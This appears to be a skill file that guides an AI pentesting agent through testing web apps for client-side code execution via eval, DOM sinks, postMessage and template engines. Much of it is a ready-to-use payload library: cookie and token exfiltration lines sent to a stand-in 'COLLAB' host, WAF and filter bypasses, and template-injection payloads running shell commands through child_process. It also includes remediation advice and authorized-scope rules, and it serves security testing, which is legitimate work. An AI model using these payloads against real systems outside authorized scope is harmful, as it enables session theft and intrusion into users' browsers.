---
skill: local-code-execution
name: Local Code Execution Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-79, CWE-94, CWE-95]
tags: [vapt, js, client-side, code-execution, local]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, js_endpoints, js_files, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Local Code Execution

## Purpose
Detect **code execution in the client / local context** — JavaScript
injected into a context where it is evaluated (`eval`, `Function`,
`setTimeout(string)`, DOM sinks, `postMessage` handlers, client-side
template engines). Distinct from XSS by **primary focus on the code
execution sink** rather than HTML injection.

> **Overlap note:** This skill is a taxonomy entry for "local code
> execution" (client-side, vs "remote" server-side). It overlaps
> `12-dom-xss` (DOM-based XSS) and `17-javascript-injection` (JS
> injection). Report once per root cause. The distinction:
> - **XSS** — HTML injection that carries script.
> - **Local Code Execution** — JavaScript injected into a code-eval
>   context (eval, Function, DOM sink, postMessage → eval).
> - **Both can be the same bug** — report the root cause once with
>   the classification that best fits the sink.

## Cross-references
- `12-dom-xss` — DOM-based XSS (source → sink)
- `17-javascript-injection` — JS injection into eval contexts
- `10-reflected-xss` / `11-stored-xss` — HTML injection variants
- `15-mutation-xss` — mXSS
- `41-code-injection` — server-side code injection (contrast)

## When to Use
- Client asks "can code execute in the browser?" as an outcome.
- SPA / client-side-heavy apps.
- JS-heavy frameworks (React, Vue, Angular, Svelte, Solid).
- Client-side template engines (Handlebars, lodash templates,
  AngularJS, EJS-in-browser).
- `postMessage` handlers.
- `window.name` / `location` / `document.referrer` → sink flows.
- Anywhere a JS sink is reachable from user-controllable source.

## Preconditions & Signals
- JS uses `eval`, `Function`, `setTimeout(string)`,
  `setInterval(string)`, `document.write`, `innerHTML`,
  `outerHTML`, `insertAdjacentHTML`, `script.src` (dynamic),
  `import()`, `require()` (dynamic).
- Client-side template engine.
- `postMessage` with `eval`.
- `JSON.parse` misuse (rare).
- `location` / `hash` / `search` / `referrer` / `window.name` /
  `localStorage` / `document.cookie` as source.
- Third-party JS libraries with known eval sinks.
- Browser extensions / WebViews / Electron.

## Agent Workflow

### Phase 0 — Source/sink identification
1. **Enumerate JS files** — `get_sitemap` + `get_proxy_history` for
   `.js` files and inline `<script>` blocks.
2. **Grep for sinks**:
   ```regex
   eval\(
   new Function\(
   setTimeout\(['"].*['"]     (string argument)
   setInterval\(['"].*['"]
   document\.write\(
   innerHTML\s*=
   outerHTML\s*=
   insertAdjacentHTML\(
   \.append\(
   \.prepend\(
   \.html\(
   \.src\s*=
   \.href\s*=
   import\(
   require\(
   window\.location\s*=
   location\.href\s*=
   location\.assign\(
   location\.replace\(
   document\.location\s*=
   ```
3. **Grep for sources**:
   ```regex
   location\.hash
   location\.search
   location\.href
   location\.pathname
   document\.referrer
   document\.URL
   document\.documentURI
   window\.name
   localStorage\.getItem
   sessionStorage\.getItem
   document\.cookie
   postMessage\s*\(
   addEventListener\(['"]message['"]
   ```

### Phase 1 — Data flow tracing
4. **Trace source → sink** — for each sink, trace backward to
   identify the source. Tools:
   - Manual code reading
   - `Burp DOM Invader` (browser extension)
   - `Chrome DevTools` (breakpoints on sink)
   - `dom-tracker` / `dom-invader` / `javascript-deobfuscator`
   - `semgrep` rules for source→sink flows
5. **Determine exploitability** — source attacker-controllable? sink
   evaluates code? sanitisation in between?
6. **Categorise**:
   - **Direct eval** — `eval(location.hash)` → trivial.
   - **String setTimeout** — `setTimeout(location.hash, 0)`.
   - **innerHTML** — HTML injection sink (cross-ref `12`).
   - **DOM template** — `element.innerHTML = data`.
   - **postMessage → eval** — origin unchecked.
   - **window.name → eval** — cross-navigation persistence.
   - **document.referrer → eval** — cross-origin.

### Phase 2 — Payload crafting
7. **Craft payload for the sink**:
   - `eval` context → direct JS code.
   - `Function` context → JS code as body.
   - `setTimeout(string)` → JS code.
   - `innerHTML` → HTML + JS (cross-ref `10`).
   - DOM template → template syntax (AngularJS / Handlebars).
   - `postMessage` → JS string sent via `postMessage`.
   - `window.name` → JS string set in `window.name`.
8. **Test with alert / canary**:
   ```javascript
   alert(document.domain)
   fetch('https://COLLAB/?c='+btoa(document.cookie))
   window.__xss = 1
   ```
9. **Confirm execution** — Playwright/Puppeteer headless browser;
   check `window.__xss` or OOB callback.

### Phase 3 — Encoding / WAF bypass
10. **Encoding**:
    - URL-encode: `%61lert(1)` → `alert(1)`
    - Unicode escape: `\u0061lert(1)`
    - Hex escape: `\x61lert(1)`
    - Octal escape: `\141lert(1)`
    - JS string concat: `'al'+'ert(1)`
    - `String.fromCharCode`: `String.fromCharCode(97,108,101,114,116,40,49,41)`
    - `atob`: `eval(atob('YWxlcnQoMSk='))`
    - Template literals: `` eval(`${'al'}ert(1)`) ``
11. **Bypass filter / WAF**:
    - Case: `EvAl(1)` — eval is case-sensitive but some filters are not
    - Comments: `eval/*x*/(1)`
    - Newlines: `eval\n(1)`
    - Backticks: `` eval`alert(1)` ``
    - Comma operator: `(0,eval)('alert(1)')` — indirect eval (global scope)
    - Bracket notation: `window['ev'+'al']('alert(1)')`
    - `constructor.constructor`: `[]['filter']['constructor']('alert(1)')()`

### Phase 4 — Confirm + escalate
12. **Impact**:
    - Read cookies (non-`HttpOnly`).
    - Read `localStorage` / `sessionStorage`.
    - Fetch same-origin endpoints (CSRF-equivalent).
    - Read DOM (sensitive page content).
    - Keylog (in-page).
    - Redirect.
    - Bypass CSP (if weak).
    - Chain to stored XSS.
13. **Escalate**:
    - Stored client-side code execution (e.g., stored `window.name`).
    - Cross-user code execution (admin panel rendering).
    - Chain with CSRF-like behavior (fetch admin endpoints).
14. **Confirm + evidence** — browser headless execution, OOB
    callback, storage dump.

### Phase 5 — Report
15. One finding per root cause. Cross-reference `12`/`17` if they
    cover the same sink.
16. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library

**Direct eval**
```javascript
alert(1)
alert(document.domain)
fetch('https://COLLAB/?c='+btoa(document.cookie))
window.__xss=1
```

**setTimeout / setInterval string**
```javascript
alert(1)
document.location='https://COLLAB/?c='+document.cookie
```

**Function constructor**
```javascript
new Function('alert(1)')()
Function('alert(1)')()
```

**Indirect eval**
```javascript
(0,eval)('alert(1)')
window.eval('alert(1)')
[].filter.constructor('alert(1)')()
[].map.constructor('alert(1)')()
[].sort.constructor('alert(1)')()
```

**Constructor chain (bypasses some filters)**
```javascript
[]['filter']['constructor']('alert(1)')()
''['constructor']['constructor']('alert(1)')()
(0,Function)('alert(1)')()
```

**innerHTML / outerHTML (HTML injection class)**
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
```

**location sink**
```javascript
javascript:alert(1)
javascript:fetch('https://COLLAB/?c='+btoa(document.cookie))
```

**postMessage → eval**
```javascript
// Attacker page
targetWindow.postMessage('alert(1)', '*');

// Target page
window.addEventListener('message', function(e) {
  eval(e.data);
});
```

**postMessage → document.write**
```javascript
targetWindow.postMessage('<img src=x onerror=alert(1)>', '*');
```

**postMessage → innerHTML**
```javascript
targetWindow.postMessage('<img src=x onerror=alert(1)>', '*');
```

**window.name → eval**
```javascript
// Attacker page
window.name = 'alert(1)';
location = 'https://target/page';

// Target page
eval(window.name);
```

**location.hash → eval**
```javascript
// URL
https://target/page#alert(1)

// Target page
eval(location.hash.slice(1));
```

**location.search → eval**
```javascript
// URL
https://target/page?code=alert(1)

// Target page
eval(new URLSearchParams(location.search).get('code'));
```

**AngularJS template injection**
```javascript
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{a=toString().constructor.prototype;a.charAt='';[].join(a,'alert(1)')}}
```

**Handlebars (client-side)**
```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return alert(1);"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Lodash template injection**
```javascript
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%= (function(){return process}()).mainModule.require('child_process').execSync('id') %>
```
(Client-side: `process` not available; server-side template → RCE.)

**EJS client-side**
```javascript
<%= 7*7 %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**Bypass — string concat**
```javascript
'al'+'ert(1)'
'ale'+'rt(1)'
String.fromCharCode(97,108,101,114,116,40,49,41)
```

**Bypass — base64**
```javascript
eval(atob('YWxlcnQoMSk='))
eval(decodeURIComponent(atob('YWxlcnQoMSk=')))
```

**Bypass — unicode escape**
```javascript
\u0061lert(1)
alert\u0028\u0031\u0029
```

**Bypass — bracket notation**
```javascript
window['ev'+'al']('alert(1)')
top['al'+'ert'](1)
```

**Bypass — comment / whitespace**
```javascript
eval/*x*/(1)
eval
(1)
eval`alert(1)`
```

**Bypass — prototype pollution chain (if PP exists)**
```javascript
// If app merges user JSON into config
{"__proto__": {"isAdmin": true}}
```
(Cross-ref prototype pollution; can lead to code execution in some
frameworks.)

**OOB exfil**
```javascript
fetch('https://COLLAB/?c='+btoa(document.cookie))
new Image().src='https://COLLAB/?c='+btoa(localStorage.getItem('token'))
fetch('https://COLLAB/?d='+btoa(document.body.innerHTML))
fetch('https://COLLAB/?u='+encodeURIComponent(location.href))
```

**Headless browser confirm**
```javascript
// Playwright
await page.goto('https://target/page#alert(1)');
const xssFired = await page.evaluate(() => window.__xss);
```

**DOM Invader (browser extension)**
- Install in Chrome.
- Configure canary.
- Scan page.
- Reports source → sink flows with execution proof.

**DevTools breakpoint on sink**
```javascript
// In DevTools console
function logEval() { debugger; }
const origEval = window.eval;
window.eval = function(x) { console.log('EVAL:', x); debugger; return origEval(x); };
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `window.__xss` set after payload | Client-side code exec confirmed |
| OOB callback received | Confirmed |
| Cookie exfil to collaborator | Confirmed |
| DOM diff showing injected element | Confirmed (HTML injection) |
| `eval` breakpoint hit with payload | Confirmed |
| Payload logged but not executed | Not confirmed |
| CSP blocks execution | Mitigated, not confirmed |

## False Positives
- Payload string appears in DOM but no execution (innerHTML safe
  path).
- CSP blocks inline script execution (still hardening gap).
- Payload in JSON rendered via `textContent`.
- Sanitizer strips dangerous content.
- Sink not actually reachable from attacker-controllable source.

## Burp MCP Hooks
- `get_proxy_history` + `get_sitemap` for JS files and endpoints.
- `send_http1_request` for JS file retrieval (grep locally).
- `set_active_editor_contents` for Repeater to construct URL
  payloads.
- `send_burp_collaborator` for OOB exfil.
- `get_burp_collaborator_interactions` to confirm.
- **Note**: client-side execution requires browser context — use
  Playwright/Puppeteer headless. Burp MCP cannot confirm client
  execution alone; use it for HTTP-level recon and let Playwright
  confirm execution.

## Reporting
Endpoint, source, sink, data flow, payload, browser execution
evidence, impact (session theft, DOM read, CSRF-like actions),
CVSS. Cross-reference `12`/`17`.

## Remediation
- Use safe DOM APIs (`textContent`, `createElement`,
  `setAttribute`).
- Avoid `innerHTML` / `outerHTML` / `document.write` with untrusted
  data.
- Use `DOMPurify` for HTML sanitisation.
- Avoid `eval` / `Function` / `setTimeout(string)` / `setInterval(string)`.
- Use `JSON.parse` for JSON.
- Validate `postMessage` origin strictly (`e.origin === 'https://target'`).
- Validate `window.name` / `location` sources.
- CSP with `script-src 'self'` and nonces; disallow `unsafe-inline`,
  `unsafe-eval`.
- Trusted Types (modern browsers).
- Sanitise client-side template inputs.
- `require-trusted-types-for 'script'`.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use `alert(document.domain)` or OOB canary — never exfiltrate
  real cookies/PII.
- Do not execute destructive client-side code (`localStorage.clear`,
  `sessionStorage.clear`, form submission on real data).
- Test in clean browser profile.
- Clear storage after tests.
- Log every request.

## References
- OWASP: "DOM-based XSS" (source-sink model)
- CWE-79 / CWE-94 / CWE-95
- PortSwigger: "DOM-based XSS" and "Client-side template injection"
- Google: "DOM XSS sources and sinks"
- `Burp DOM Invader` documentation

## Card

```markdown
---
skill: local-code-execution
card: true
full: full/96-local-code-execution.md
severity: high
---
# Local Code Execution — Card

## Purpose
Client-side code execution — JS via eval/Function/DOM sinks/postMessage.

## Load when
- Client asks "code exec in browser?"
- SPA / JS-heavy app
- `postMessage`, `window.name`, `location.hash` → sink
- Client-side template engines

## Signals
- JS uses `eval`, `Function`, `setTimeout(string)`, `innerHTML`
- `postMessage` handler → eval / innerHTML
- `location.hash` → sink
- `window.name` → sink
- AngularJS / Handlebars / lodash templates

## Top payloads
| Sink | Payload |
|---|---|
| `eval` | `alert(1)` / `fetch('https://COLLAB/?c='+btoa(document.cookie))` |
| `setTimeout(string)` | `alert(1)` |
| `Function` | `new Function('alert(1)')()` |
| indirect eval | `(0,eval)('alert(1)')` |
| constructor | `[]['filter']['constructor']('alert(1)')()` |
| `innerHTML` | `<img src=x onerror=alert(1)>` |
| `postMessage → eval` | `targetWindow.postMessage('alert(1)','*')` |
| `window.name → eval` | `window.name='alert(1)';location='target'` |
| AngularJS | `{{constructor.constructor('alert(1)')()}}` |

## MCP tools
`send_http1_request` (fetch JS), `send_burp_collaborator` (OOB),
`get_burp_collaborator_interactions`.
**Browser execution confirm**: Playwright/Puppeteer headless (Burp
alone cannot confirm client-side exec).

## Confirmed when
- `window.__xss` set in Playwright
- OOB callback received
- Cookie exfil hit collaborator

## Load full skill for
- Source→sink tracing (DOM Invader)
- Full bypass catalogue
- AngularJS / Handlebars / EJS specifics
- CSP bypass techniques

## Cross-refs
- DOM XSS → `12` · JS injection → `17`
- XSS → `10`/`11` · Mutation → `15`
- PostMessage origin check → separate check
```